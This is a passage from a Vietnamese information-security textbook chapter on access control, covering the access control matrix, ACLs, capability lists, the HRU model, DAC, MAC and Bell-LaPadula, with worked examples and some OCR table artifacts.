![is-textbook trang 135](../assets/is-textbook/p0135.webp)


## Trang 136
<a id="p136"></a>

Cơ sở An toàn Thông tin – 2014
135 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương VII
ĐIỀU KHIỂN TRUY NHẬP
Chương này sẽ trình bày một cách hệ thống các khái niệm và vấn đề cơ bản liên quan đến chủ đề điều khiển truy nhập (access control). Về cơ bản, cách trình bày của chúng tôi sẽ có phần khung dựa vào chương 2 và chương 14 (Access Control Matrix và
Access Control Mechanism) của [S1]. Các phần nội dung trình bày xoay quanh các mô hình điều khiển truy nhập cơ bản, ngoài ra chúng tôi còn cung cấp một ví dụ thực tế
(case study) về điều khiển truy nhập trong hệ điều hành Unix. Nội dung trình bày cụ thể của chương này
- Các khái niệm cơ bản
- Mô hình Ma trận truy nhập
- Điều khiển truy nhập tùy nghi (Discretionary Access Control – DAC)
- Điều khiển truy nhập cưỡng chế (Mandatory AC – MAC )
- Điều khiển truy nhập hướng vai trò (Role-based AC – RBAC)
- Điều khiển truy nhập trong hệ điều hành Unix
7.1 KHÁI NIỆM CƠ BẢN
Nếu như Xác thực (authentication) là pha đảm bảo an toàn đầu tiên mà hệ thống cần kiểm soát khi người sử dụng mới đăng nhập, nhằm đảm sự chính danh, thì điểu khiển truy nhập (AC: access control) là pha thứ hai quyết định xem người dùng có thể làm gì và như thế nào trong ngôi nhà hệ thống này. Trong giáo trình “Security
Engineering”, tác giả Ross Anderson có viết “Its function is to control which principals
(persons, processes, machines, …) have access to which resources in the system -- which files they can read, which programs they can execute, and how they share data with other principals, and so on”. Có thể hình dung hệ thống có một kho tập hợp các tài nguyên (files, tiến trình, cổng thiết bị …) mà NSD (thông qua tiến trình thực hiện) có thể được cho phép truy nhập đến một mức độ nào đó (từ không được phép đến toàn quyền), và cũng có thể chia sẻ những quyền truy nhập mà mình có này với các NSD khác. Một cơ chế điều khiển truy nhập cụ thể (AC mechanism) sẽ quyết định toàn bộ câu chuyện cho phép và chia sẻ quyền sử dụng tài nguyên này.
Ý nghĩa mang tính nền móng của AC cho thấy tầm quan trọng và sự phổ biến rộng rãi của nó. Dễ nhìn thấy AC có mặt ở hầu khắp các ứng dụng liên quan đến doanh


## Trang 137
<a id="p137"></a>

Cơ sở An toàn Thông tin – 2014
136 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội nghiệp, các hệ cơ sở dữ liệu, và đương nhiên là các hệ điều hành và trình điểu khiển thiết bị phần cứng. Đương nhiên khái niệm về AC đã ra đời từ rất sớm khi mà một cỗ máy tính toán không phải được chế tạo cho chỉ một NSD mà là một tập hợp người, chia sẻ sử dụng, với các nhiệm vụ (và kéo theo nó là pham vi sử dụng tài nguyên) khác nhau mà có thể rất phong phú. Vậy mô hình đầu tiên về AC đã được hình thành như thế nào và từ bao giờ?
Mô hình đầu tiên được biết đến về AC là một mô hình rất cơ bản, mô hình ma trận điều khiển truy nhập (access control matrix), được đưa ra để nghiên cứu cơ chế bảo vệ hệ thống (Protection), tức là thuộc về những nghiên cứu đầu tiên trong lĩnh vực anh toàn thông tin. Mô hình bảo vệ này được đưa ra bởi Lampson (1971), sau đó được làm mịn hơn bởi Graham và Denning (1972) và được nâng cao thành một mô hình khái quát về bảo vệ hệ điều hành (“Protection in Operating Systems”, 1976). Ở đây các tác giả khái quát khái niệm hệ thống như một máy trạng thái, trong đó tình trạng an toàn
(được bảo vệ của hệ thống) được gọi là trạng thái bảo vệ (protection state). Trạng thái bảo vệ này có thể mô tả bằng các thuộc tính chế độ cài đặt của hệ thống có liên quan đến bảo vệ. Sự hoạt động không ngừng của hệ thống sẽ gây nên sự chuyển dịch của trạng thái bảo vệ. Chẳng hạn như sự thay đổi quyền tương tác của một NSD với hệ thống, dù chỉ là thêm vào hay bớt đi khả năng sử dụng đối với một tệp dữ liệu.
7.2 MA TRẬN ĐIỀU KHIỂN TRUY NHẬP
7.2.1 Khái niệm chung
Ma trận điều khiển truy nhập (Access Control Matrix – ACM) là một công cụ hình thức cơ bản để thể hiện trạng thái bảo vệ hệ thống một cách chi tiết và chính xác.
Nó sẽ cung cấp thông tin chi tiết và chính xác rằng, tại thời điểm đang xét, một tài nguyên nào đó có thể được truy nhập bởi một NSD nào đó với những quyền cho phép cụ thể xác định nào đó. Cụ thể là, mô hình được đặc trưng bởi bộ ba (S,O,R) trong đó:
- S={s1
,s2
, …, sn
}: tập hợp các chủ thể (subjects) có thể yêu cầu truy nhập đến tài nguyên, ví dụ như NSD (users) hay các tiến trình kích hoạt bởi NSD
- O={o1
,o2
, …, om
}: tập hợp các đối tượng truy nhập (objects) tức là các tài nguyên, phổ biến là các tệp dữ liệu lưu trữ.
- R={r1
,r2
, …, rk
}: tập các quyền cụ thể xác định sẵn mà mỗi phần tử của S có thể có đối với mỗi phần tử của O
Như vậy trong MCM, mỗi chủ thể sẽ ứng với một dòng, còn mỗi đối tượng sẽ ứng với một cột còn mỗi ô của ma trận sẽ liệt kê các quyền (nằm trong R) mà chủ thể ở dòng tương ứng có thể sử dụng đối với đối tượng ở cột tương ứng, A[si
, oj
] = { rx
, …, ry
}. Nói một cách nôm na, nó giống như một “quyển sổ kê khai tài sản” lớn cho biết tình trạng được bảo vệ chi tiết và cụ thể của mỗi tài sản, tức là thông tin về những đối tượng có thể sử dụng tài sản cùng với thông tin về quyền sử dụng cụ thể của mỗi đối tượng này. Mỗi ACM như một ảnh chụp của trạng thái bảo vệ tại mỗi thời điểm. Khi có


## Trang 138
<a id="p138"></a>

Cơ sở An toàn Thông tin – 2014
137 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội chuyển dịch trang thái (state transition), ma trận với các phần tử trong ô dữ liệu nào đó sẽ bị thay đổi.
Ví dụ 7.1 Hãy xem xét một thiết bị tính toán đơn giản có một tiểu hệ điều hành, trong đó chỉ có 2 chủ thể là tiến trình p và q và 2 tệp dữ liệu f và g. Các quyền có thể là đọc (Read), viết sửa (Write), gọi thực hiện (eXecute), ghi thêm (Append) và làm chủ
(Own). Một ma trận cụ thể ví dụ có thể giống như sau:
F g p q
p Rwo r rwxo w
q A ro r rwxo
Tại A[p,f]= “rwo”, cho thấy tiến trình p là chủ sở hữu dữ liệu f đồng thời có đủ quyền đọc và viết với f. A[p,q]=”w” cho thấy tiến trình p có thể gửi tin (viết) cho tiến trình q, còn q có quyền nhận tin (đọc) từ p vì A[q,p] = “r”. Mỗi tiến trình có đầy đủ quyền đối với chính mình (“rwxo”)
Trên lý thuyết, sự thiết lập của ma trận truy nhập (ACM) là rất hữu lý. Tuy nhiên nếu cài đặt trực tiếp một ma trận như vậy lại là không thể vì nó vừa quá lớn, vừa quá lãng phí. Trong thực tế, một ma trận như vậy cho một hệ điều hành kiểu Unix sẽ lớn không thể tưởng tượng được: cần nhớ rằng bất kỳ tệp dữ liệu nào cũng sẽ chiếm một cột của bảng này. Lãng phí cũng rất lớn do đa phần các ô của bảng sẽ rỗng do hầu hết tài nguyên ở dạng chỉ dành cho một NSD hoặc một nhóm nhỏ NSD, tức là chỉ một số ít dòng của bảng. Đó là chưa kể với kích thước quá lớn, khả năng lưu trữ toàn bộ ma trận tại bộ nhớ trong là rất thấp, do đó các thao tác truy cập, tìm kiếm sẽ lâu, đến mức không thể chấp nhận được đối với thực tế ứng dụng của các hệ điều hành. Vì vậy, người ta cần nghiên cứu các cách cái đặt gián tiếp ACM để mang lại tính khả thi cao hơn.
Các giải pháp để cài đặt ACM một cách khả thi đều dựa trên nguyên tắc chung là phân rã ma trận để tiện lưu trữ và truy xuất đồng thời biểu diễn các thành phần này bằng các khái niệm biểu hiện (đối tượng quản lý của hệ điều hành) thích ứng với phạm vi mới. Cụ thể có các giải pháp phổ biến sau:
- Phân rã theo cột: tạo nên đối tượng quản lý là các danh sách điều khiển truy nhập (access control list: ACL). Các ACL sẽ được gắn vào các đối tượng tài nguyên (object), cung cấp danh sách các NSD và quyền có thể truy nhập đến đối tượng
- Phân rã theo dòng: tạo nên các danh sách khả năng (capability list), được gắn với các chủ thể (NSD), cung cấp danh sách các tài nguyên mà chủ thể có thể sử dụng với quyền truy nhập cụ thể tươn ứng.
- Thông qua các biểu diễn gián tiếp khác, ví dụ như khóa, nhóm, vai trò, …


**Bảng (nhận dạng tự động):**

|  | F |  | g | p | q |
|---|---|---|---|---|---|
| p | Rwo | r |  | rwxo | w |
| q | A | ro |  | r | rwxo |


![is-textbook trang 138](../assets/is-textbook/p0138.webp)


## Trang 139
<a id="p139"></a>

Cơ sở An toàn Thông tin – 2014
138 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tất cả các giải pháp này đều cố gắng tạo ra một môi trường hoạt động có ngữ nghĩa sử dụng thuận tiện nhất.
7.2.2 Danh sách quyền truy nhập (Access Control List: ACL)
Danh sách quyền truy nhập (ACL) sẽ được gắn vào dữ liệu điều khiển của mỗi tài nguyền (v/d tệp dữ liệu). Chẳng hạn, dữ liệu điều khiển của một file F sẽ được gắn một danh sách các truy nhập có thể như (U:r,w,o; V:w; S:r); qua đó, hệ thống cho phép một chủ thể U có quyền làm chủ, được đọc và sửa lên F, và chủ thể V được sửa, chủ thể S được đọc đối với tệp F.
Nguyên tắc chung của giải pháp ACL là hết sức đơn giản, rõ ràng, nhưng việc cài đặt cụ thể có thể sẽ khác nhau ở các hệ thống khác nhau. Một giải pháp sử dụng
ACL cụ thể sẽ phải đưa ra các câu trả lời và biện pháp cài đặt chi tiết cho các vấn đề sau:
- Ai được phép cập nhật lên ACL của mỗi đối tượng tài nguyên?
- Những loại sửa đổi cập nhật nào là được phép?
- Nếu có những đặc quyền truy nhập (permission) có mâu thuẫn với nhau thì giải quyết như thế nào?
- Giải quyết ra sao cho thủ tục rút phép (revocation)?
Để đảm bảo đáp ứng cho các vấn đề trên một cách hiệu quả, các hệ điều hành thường sử dụng thêm các khái niệm chủ nhân (owner) và nhóm (group). Mỗi đối tượng sẽ có một hoặc một nhóm các chủ nhân, tức là các chủ thể được phép sửa đổi cập nhật lên ACL. Điều này cho phép giảm sự tập trung của việc quản lý cấp phép sử dụng vào người quản trị trưởng (superuser/admin). Thông thường bất kỳ NSD nào tạo ra một tài nguyên mới sẽ là chủ nhân của đối tượng này, và có thể cấp phép sử dụng cho các NSD khác với các quyền cho phép cụ thể khác nhau (permission), thậm chí là cho phép cả quyền làm chủ (đồng chủ nhân). Rõ ràng cách tiếp cận này cho phép sự mềm dẻo, và tính phân tán cao trong công tác quản trị. Tuy nhiên, nó có những nhược điểm rõ ràng về mặt an toàn. Điểm yếu điển hình nhất có thể xảy ra là một đối tượng có thể có nhiều hơn một chủ nhân và các chủ nhân có thể có những mong muốn và cách quản trị trái ngược nhau dẫn đến những mâu thuẫn trong việc ban phát quyền. Nhưng qui định bảo mật có thể sẽ bị vi phạm khi việc chuyển giao quyền chủ nhân bị lợi dụng, khai thác quá mức.
Bên cạnh khái niệm chủ nhân, sự giới thiệu khái niêm nhóm sẽ giúp cho tác vụ quản trị cấp phép phát quyền được đơn giản hóa hơn nữa. Nhóm là tập con các NSD được xác định thông qua một tên nhóm và khi một chủ nhân cấp phép cho một nhóm thì tất cả các NSD trong nhóm đều được hưởng quyền khai thác tài nguyên đó. Nhờ có khái niệm nhóm này việc quản trị cấp phép/rút phép sẽ thực hiện nhanh hơn, mang tính hàng loạt.


## Trang 140
<a id="p140"></a>

Cơ sở An toàn Thông tin – 2014
139 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
7.2.3 Danh sách năng lực (capabilility list)
Đây là cách tiếp cận của việc phân hoạch ma trận theo dòng, từng là theo chủ thể (subject). Tài khoản của mỗi chủ thể sẽ chứa một cấu trúc dữ liệu để lưu tất cả các quyền truy nhập tài nguyên mà chủ thể này có, tức là một danh sách năng lực truy nhập
(capability list). Danh sách truy nhập này cần phải được tạo ra nhỏ nhất có thể, vừa đủ có thể làm việc theo đúng chức năng của chủ thể -- đây chính là nguyên lý khá phổ biến trong CNTT, với tên gọi nguyên lý tối thiểu đặc quyền (principle of least priviledge) . Một ví dụ cho tiếp cận sử dụng danh sách truy nhập là hệ điều hành EROS
(http://www.eros-os.org/eros.html).
Ví dụ 7.2 Sau đây là hai danh sách truy nhập ứng với hai chủ thể Fred và Jane trong một hệ điều hành kiểu Unix:
Fred → /dev/console(RW)→ fred/prog.c(RW) → fred/letter(RW) →
/usr/ucb/vi(X)
Jane → /dev/console(RW) → fred/prog.c(R) → fred/letter()→ usr/ucb/vi(X)
Bên cạnh hai tiếp cận phổ biến hơn nói trên, người ta cũng đề xuất các phương án khác. Chẳng hạn như ACT (Access Control Triples), tức là danh sách các bộ ba
(chủ thể, đối tượng, quyền truy nhập) được lưu trong một cấu trúc bảng; nó chính là biểu diễn rút gọn của ma trận toàn thể bằng cách triệt tiêu toàn bộ các ô dữ liệu trống.
Cách tiếp cận khác sử dụng các khái niệm riêng như Lock và key: các tài nguyên có cấu trúc điều khiển gọi là lock mà chủ thể nào muốn sử dụng thì phải có key tương ứng
(cũng là một thông tin điều khiển). Cách tiếp cận này phối hợp cả hai kiểu sử dụng
ACL (danh sách truy nhập) và CL (danh sách năng lực).
Ví dụ 7.3. Một ma trận nhỏ có thể được biểu diễn theo cả 3 cách - dùng ACL,
CL và ACT.
Sử dụng ACL
File 1 File 2
Joe:Read Joe:Read
Joe:Write Sam:Read
Joe:Own Sam:Write
Sam:Own
Sử dụng CL
Joe: File 1/Read, File 1/Write, File 1/Own, File 2/Read
Sam: File 2/Read, File 2/Write, File 2/Own
Sử dụng ACT


**Bảng (nhận dạng tự động):**

| File 1 | File 2 |
|---|---|
| Joe:Read Joe:Write Joe:Own | Joe:Read Sam:Read Sam:Write Sam:Own |


## Trang 141
<a id="p141"></a>

Cơ sở An toàn Thông tin – 2014
140 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Subject Access Object
Joe Read File 1
Joe Write File 1
Joe Own File 1
Joe Read File 2
Sam Read File 2
Sam Write File 2
Sam Own File 2
Ba cách làm này đều cùng biểu diễn chung một trạng thái của một hệ thống truy nhập với hai chủ thể là Sam và Joe và hai đối tượng tài nguyên là File 1 và File 2
7.3 MÔ HÌNH HARRISON-RUZZO-ULLMAN VÀ ĐIỀU KHIỂN
TRUY NHẬP TÙY NGHI
Điều khiển truy nhập tùy nghi (Discretionary Acess Control - DAC) là sự thể hiện của nguyên lý: quyền truy nhập (right) cho từng cặp (chủ thể, đối tượng) có thể được xác định riêng rẽ và có thể quyết định bởi chủ thể chủ nhân của đối tượng
(owner). Nguyên lý này là đối lập với nguyên lý điều khiển dựa trên chính sách chung của hệ thống mà ta sẽ nói tới khi bàn về mô hình điều khiển cưỡng chế (Mandatory
Access Control – MAC) ở mục tiếp theo. Trước hết ta hãy làm quên với một mô hình mang tính hình thức cao mang tên 3 tác giả đã đề xuất nó, tức là mô hình Harrison-
Ruzzo-Ullman (viết tắt là HRU). Mô hình này có thể coi là một phiên bản mang tính hình thức (formal model) của DAC.
7.3.1 Mô hình Harrison-Ruzzo-Ullman (HRU)
Về mặt lý thuyết, mô hình HRU là một cố gắng khái quát hóa (hình thức hóa) các khái niệm về trạng thái bảo vệ và ma trận truy nhập, hướng tới mô tả các hoạt động của hệ điều hành và tính an toàn của nó. Nhờ có mô hình này, các tiếp cận cụ thể về điều khiển truy nhập có thể được đặc tả dễ dàng hơn, các chính sách và thuộc tính về
ATBM có thể được đặc tả chính xác hơn. Đặc biệt bài toán An toàn (Safety problem) đã được hình thành trên cơ sở mô hình và việc đánh giá một hệ thống có đang ở trạng thái an toàn hay không là có thể biết (quyết định) được.
Như đã nói ACM xác định trạng thái bảo vệ hiện thời của hệ thống (protection state). Một hệ thống được quan niệm là an toàn nếu như trạng thái hiện thời của nó nằm trong khu vực an toàn, xác đinh bởi một tập các trạng thái an toàn Q mà người thiết kế chính sách mong muốn. Nếu ta gọi P là tập tất cả các trạng thái mà hệ thống có thể đạt đến thì P\Q chính là tập các trạng thái không an toàn. Tuy nhiên rõ ràng người ta không thể liệt kê hết các trạng thải của Q (vì quá lớn) nên chỉ có thể mô tả nó bằng các đặc tính cần thiết. Mỗi một hành động của hệ điều hành (do sự vận động của hệ thống) như sự thực hiện của 1 lệnh sẽ tạo nên một chuỗi các chuyển dịch trạng thái. Bài


**Bảng (nhận dạng tự động):**

| Subject Access |  | Object |  |
|---|---|---|---|
| Joe | Read |  | File 1 |
| Joe | Write |  | File 1 |
| Joe | Own |  | File 1 |
| Joe | Read |  | File 2 |
| Sam | Read |  | File 2 |
| Sam | Write |  | File 2 |
| Sam | Own |  | File 2 |


## Trang 142
<a id="p142"></a>

Cơ sở An toàn Thông tin – 2014
141 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội toán Safety problem được đặt ra như là vấn đề làm sao để đánh giá một chuỗi dịch chuyển trạng thái có an toàn hay không, tức là có đưa trạng thái hệ thống thay đổi chỉ trong Q hay chạy ra ngoài P\Q.
Hiện nay người ta chưa giải quyết triệt để bài toán nói trên mà mới chỉ có những kết quả cục bộ, có thể đánh giá được tính an toàn trong một số điều kiện nào đó. Tức là bài toán thuộc loại ra quyết định này (an toàn hay không) chỉ mới giải được khi đưa về những trường hợp đặc biệt với một số điều kiện đủ tốt. Cách tiếp cận chính ở đây là qui các biến đổi trạng thái về một dạng chuẩn nào đó, tiện lợi để đánh giá chúng.
Người ta đã chứng minh được rằng mỗi chuyển dịch (phát sinh từ một lệnh hệ điều hành) đều có thể được chuyển về một chuỗi gồm các thao tác nguyên tố cơ bản, tác động lên ACM. Nhờ đó việc đặc tả chuỗi chuyển dịch và đánh giá tính an toàn của chúng có thể thực hiện được. Các thao tác cơ bản này là như sau:
- Tạo mới: create subject s; create object o
- Việc tạo mới mỗi chủ thể hay đối tượng nay sẽ tương ứng tạo mới một dòng hay cột của ACM
- Xóa bỏ: destroy subject s; destroy object o
- Sẽ xóa bỏ dòng/cột tương ứng của ACM
- Cấp quyền: enter r into A[s, o]
- Thêm vào quyền r cho chủ thể s đối với đối tượng o.
- Thu quyền: delete r from A[s, o]
- Thu hồi quyền r khỏi chủ thể s đối với đối tượng o
Như vậy một tiến trình p khởi tạo một tệp dữ liệu mới f với các quyền read, write cho nó, sẽ có thể viết dưới dạng một lệnh gồm một chuỗi các thao tác nguyên tố như sau:
command create•file(p, f)
create object f;
enter own into A[p, f];
enter r into A[p, f];
enter w into A[p, f];
end
Một ví dụ khác, việc cấp phát quyền làm chủ cho một tiến trình p đối với tệp g được biểu hiện command make•owner(p, g)
enter own into A[p, g];
end


## Trang 143
<a id="p143"></a>

Cơ sở An toàn Thông tin – 2014
142 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
7.3.2 Điều khiển truy nhập tùy nghi (Discretionary Access Control –
DAC)
Điều khiển truy nhập DAC là một thể loại điều khiển truy nhập được sử dụng sớm và phổ biến nhất trong các hệ điều hành từ thời buổi sơ khai. Nó không có một định nghĩa chặt chẽ, chính xác vì không phải do một tác giả đưa ra mà hình thành một cách tự nhiên trong thực tế. Cho đến nay DAC vẫn là mô hình được ưa dùng phổ biến trong các hệ điều hành hiện đại. Đặc trưng gắn liền với nó là sự sử dụng khái niệm chủ nhân của mỗi đối tượng, tức là chủ thể có quyền cấp và kiểm soát khả năng truy nhập của các chủ thể khác đối với đối tượng này. Có thể thấy, mô hình này khá gắn bó với tiếp cận cài đặt ACL đối với ACM (sử dụng danh sách quyền truy nhập ACL). Bản thân quyền làm chủ cũng là một thứ quyền có thể cấp phát được. Do đó các quyền truy nhập có thể lan truyền trên các chủ thể.
Ví dụ 7.3 Về định nghĩa của DAC, nguồn Wikipedia nói như sau:
In computer security, discretionary access control (DAC) is a type of access control defined by the Trusted Computer System Evaluation Criteria" as a means of restricting access to objects based on the identity of subjects and/or groups to which they belong. The controls are discretionary in the sense that a subject with a certain access permission is capable of passing that permission (perhaps indirectly) on to any other subject (unless restrained by mandatory access control)".
Điều khiển truy nhập tùy nghi tạo nên sự linh hoạt mềm dẻo tối đa cho việc quản lý quyền truy nhập. Tuy nhiên sự phân tán cao độ của việc quản lý, cũng như sự cho phép dễ dãi trong việc cấp phát quyền, có thể tạo ra sự lan truyền quyền một cách không mong muốn, tức ra tạo ra những vấn đề an toàn bảo mật. Sự mềm dẻo dễ dãi này rất dễ bị khai thác, và hệ thống dễ bị tổn thương và không thể chống lại những nguồn và hình thức tấn công như: Trojan horse (con ngựa thành Troy), mã độc, lỗi phần mềm,
NSD nội bộ có ý đồ xấu. Nguyên nhân chủ yếu như đã nói, hệ thống không thể kiểm soát được luồng thông tin (information flow) về điểu khiển truy nhập, do đó những kẻ chỉ là khách vãng lai hoặc vai trò thứ yếu trong hệ thống cũng có thể dần dần thu hoạch được những quyền truy nhập đối với những đối tượng quan trọng của hệ thống.
7.4 ĐIỀU KHIỂN TRUY NHẬP CƯỠNG CHẾ (MANDATORY
ACCESS CONTROL – MAC)
Ngược với DAC, Điều khiển Truy nhập Cưỡng chế (Mandatory Access
Control – MAC), không cho phép các cá nhân chủ thể toàn quyền quyết định sự truy cập cho mỗi đối tượng mà cưỡng chế sự truy nhập tất cả các đối tượng theo một chính sách chung, được qui định bởi một cơ chế phân loại cấp bậc. Theo sự phân loại này các chủ thể được phân loại và được gán nhãn cấp bậc, thể hiện tầm quan trọng (đặc quyền) cao hay thấp trong hệ thống (xét trên phương diện an toàn bảo mật), và các đối tượng


## Trang 144
<a id="p144"></a>

Cơ sở An toàn Thông tin – 2014
143 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội cũng được phân loại và gán nhãn thể hiện tính mật, tức là cần bảo vệ, cao hay thấp.
Cấp bậc của chủ thể (security class) phải đủ cao thì mới có thể truy nhập được vào một đối tượng có một nhãn bảo mật mức nào đó (security clearance). Thông thường, Cấp của chủ thể cần phải không thấp hơn Mức bảo mật của đối tượng. Tóm lại, một luật truy nhập chung sẽ áp dụng để ra quyết định cho tất cả các yêu cầu truy nhập thay vì sự quản lý phân tán của các chủ nhân đối tượng như ở trong mô hình MAC.
Ví dụ 7.4 Về định nghĩa của MAC, nguồn Wikipedia nói như sau:
In computer security, mandatory access control (MAC) refers to a type of access control by which the operating systemconstrains the ability of a subject or initiator to access or generally perform some sort of operation on an object or target. In practice, a subject is usually a process or thread; objects are constructs such as files, directories, TCP/UDP ports, shared memory segments, IO devices etc. Subjects and objects each have a set of security attributes. Whenever a subject attempts to access an object, an authorization rule enforced by the operating system kernel examines these security attributes and decides whether the access can take place. Any operation by any subject on any object will be tested against the set of authorization rules (aka policy) to determine if the operation is allowed. A database management system, in its access control mechanism, can also apply mandatory access control; in this case, the objects are tables, views, procedures, etc.
Bên cạnh việc khống chế truy nhập thông qua cấp bậc của chủ thể và mức an toàn của đối tượng, một khái niệm cũng thường được sử dụng là sự phân nhóm theo thể loại thông tin. Thông tin trong hệ thống được phân loại theo các nhóm thể loại
(cathegories), mà cũng được áp dụng cho cả chủ thể và đối tượng. Mỗi nhãn của mỗi chủ thể hay đối tượng sẽ có hai thành phần (cấp/mức, nhóm thể loại) trong đó nhóm thể loại được hiểu như một tập con của tập vũ trụ tất cả dạng các thông tin có thể có.
Một cách khái quát, mỗi nhãn sẽ là một phần tử trong không gian tích đề-các (A,C) trong đó không gian của cấp/mức A có một quan hệ thứ tự đầy đủ trên đó còn không gian thể loại C là không gian các tập con có một dạng quan hệ thứ tự bán phần (tức là quan hệ tập con).
Có thể thấy luật truy nhập được xây dựng trên một quan hệ so sánh nhãn, mà hay được gọi là dominate tức là “chiếm ưu thế hơn” hay “cao hơn”. Một nhãn (A,C) là ưu thế hơn (dominate) nhãn (A’,C’) nếu và chỉ nếu A≥A’ và C⊇C’. (Lưu ý rằng nếu dấu bằng xảy ra ở cả 2 chỗ thì cũng vẫn được chấp nhận.) Chú ý rằng, đã có một sự khái quát gộp chung lại của khái niệm cấp bậc của chủ thể và mức bảo mật của đối tượng thông tin. Chính vì vậy nhãn của chủ thể và nhãn của đối tượng thông tin có thể cùng đưa vào một không gian chung để so sánh và tạo nên tính đơn giản của qui luật truy nhập.


![is-textbook trang 144](../assets/is-textbook/p0144.webp)


## Trang 145
<a id="p145"></a>

Cơ sở An toàn Thông tin – 2014
144 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Ví dụ 7.5 Trong một hệ thống quản lý thông tin và điểm số của một khoa đại học, có 2 cấp/mức bảo mật là confidential (mật) và public (công khai), đồng thời có 2 thể loại thông tin là student-info (thông tin sinh viên) và dept-info (thông tin về khoa/viện). Như vậy có thể có các nhãn như:
label(Joe)=(confidential,{student-info}) label(grades)=(confidential,{student-info})
Dễ thấy luật truy nhập sẽ cho phép Joe được đọc dữ liệu grades vì nhãn của Joe không hề thua kém nhãn của grades.
Để biểu diễn quan hệ “ưu hơn” trong một hệ thống thực tế, người ta có thể vẽ một đồ thị có hướng của các nhãn (như là nút đồ thị) mà các cạnh giữa chúng thể hiện quan hệ “ưu hơn” nếu có. Tuy nhiên để tránh phức tạp người ta có thể dấu không vẽ những cạnh thể hiện tính bắc cầu mặc dù hiển nhiên quan hệ “ưu hơn” là một quan hệ bắc cầu. Biểu diễn dạng đồ thị như vậy còn gọi là lưới. Mô hình thực tế BLT mà ta sẽ trình bày sau đây cũng dựa trên cơ sở lưới như vậy.
Ví dụ 7.6 Chúng ta có thể xây dựng một đồ thị như vậy từ các nhãn có được ở hệ thống đề xuất trong ví dụ 7.5
(confidential,{student-info,dept-info})
(confidential,{student-info}) (confidential,{dept- info})
(confidential,{ }) (public,{student-info,dept-info})
(public,{student-info}) (public,{dept-info})
(public,{})


![is-textbook trang 145](../assets/is-textbook/p0145.webp)


## Trang 146
<a id="p146"></a>

Cơ sở An toàn Thông tin – 2014
145 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 7.1: Sơ đồ minh họa ví dụ 7.6
Như đã nói, ở đây ta không vẽ các cạnh mà có thể suy ra qua bắc cầu. Ví dụ như, hiển nhiên rằng (confidential,{student-info,dept-info}) là ưu thế hơn (public, {}) nhưng không thiết vẽ vào.
7.4.1 Mô hình Bell- LaPadula (BLP)
Đây là một mô hình phổ biến trong các lĩnh vực liên quan đến an ninh quốc phòng, theo tiếp cận chung MAC. Mô hình BLP chú trọng vào bảo vệ tính mật cao độ, truy nhiên vẫn hỗ trợ khả năng phi tập trung hóa, tức là không dồn toàn bộ kiểm soát và quản trị truy nhập về một nơi duy nhất. Một mặt, để đảm bảo tính cưỡng chế cao, toàn bộ các yêu cầu truy nhập phải đi qua một bộ phận kiểm soát gọi là BLP reference monitor. Bộ phận monitor này sẽ kiểm tra xem yêu cầu truy nhập này có thỏa mãn các luật bảo mật chung, nếu đáp ứng mới thông qua. Tuy nhiên cũng có những chủ thể đặc biệt được coi là đáng tin cậy, luôn được thông qua. Các cấp bậc/thang mức được sử dụng là tối mật (Top Secret – TS), mật (Secret – S), nội bộ (Confidential – C) và Còn lại (Unclassified – UC) . BLP cũng cho phép phối hợp cả hai dạng cơ chế cưỡng chế và tùy nghi, trong đó cơ chế sử dụng bộ kiểm soát (BLP monitor) sẽ đảm bảo cưỡng chế áp dụng bộ luật chung, còn cơ chế tùy nghi có thể được thêm vào sau khi một yêu cầu truy nhập đã đáp ứng bộ luật.
Bộ luật của BLP chỉ có 2 luật cơ bản, được phát biểu hết sức đơn giản. Luật thứ nhất được gọi là Bảo mật đơn giản (Simple Security Property – SSP), trong đó một chủ thể s sẽ chỉ được phép thực hiện thao tác đọc (read) đối với một đối tượng o nếu nhãn của s là ưu thế hơn nhãn của o. Luật này áp dụng cho tất cả các chủ thể (kể cả đáng tin cậy, trusted subjects). Luật này đơn giản là không cho phép chủ thể cấp dưới được đọc biết thông tin ở cấp cao hơn, nó có thể được tóm tắt bởi 3 từ đơn giản trong tiếng Anh:
No Read Up. Khi được phối hợp với một cơ chế tùy nghi, nó sẽ được phát biểu như sau: chủ thể s được đọc đối tượng o khi và chi khi nhãn của s ưu thế hơn nhãn của o đồng thời s có được cấp phép đọc đối với o.
Luật thứ hai có cái tên đơn giản hơn nữa, *-luật (*-property), và một phát biểu dường như khá ngược đời: một chủ thể s chỉ được thực hiện thao tác viết (write) lên đối tượng o khi nhãn của o là ưu thế hơn nhãn của s. Tượng tự như với luật SSP, *-luật này cũng có một cách nói đơn giản: No Write Down. Tại sao vậy? Có thể hiểu là luật này được đưa ra để nhằm tránh việc những chủ thể ở cấp cao hơn có thể tình cờ tiết lộ thông tin cùng cấp xuống chủ thể cấp dưới. Tuy nhiên luật này chỉ áp dụng với các chủ thể không được coi là tin cậy (untrusted subjects). Tương tự như với SSP, luật này cũng có thể mở rộng để phối hợp với cơ ché tùy nghi.
Ví dụ 7.7 Các thông tin trong bảng dưới đây sẽ minh họa một hệ thống cụ thể mà BLP được áp dụng


## Trang 147
<a id="p147"></a>

Cơ sở An toàn Thông tin – 2014
146 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Security level Subject Object
Top Secret Tamara Personnel Files
Secret Samuel E-Mail Files
Confidential Claire Activity Logs
Unclassified Ulaley Telephone Lists
Theo bảng này, dễ nhận thấy chủ thể Tamara có thể đọc tất cả các dữ liệu, trong khi Claire không thể đọc Personnel Files hay Email files và Ulaley chỉ có thể đọc duy nhất Telephone Lists. Ngoài ra Tamara và Samuel sẽ không được phép viết lên
Activity Logs.
7.5 ĐIỀU KHIỂN TRUY NHẬP DỰA VAI TRÒ (ROLE-BASED
ACCESS CONTROL – RBAC)
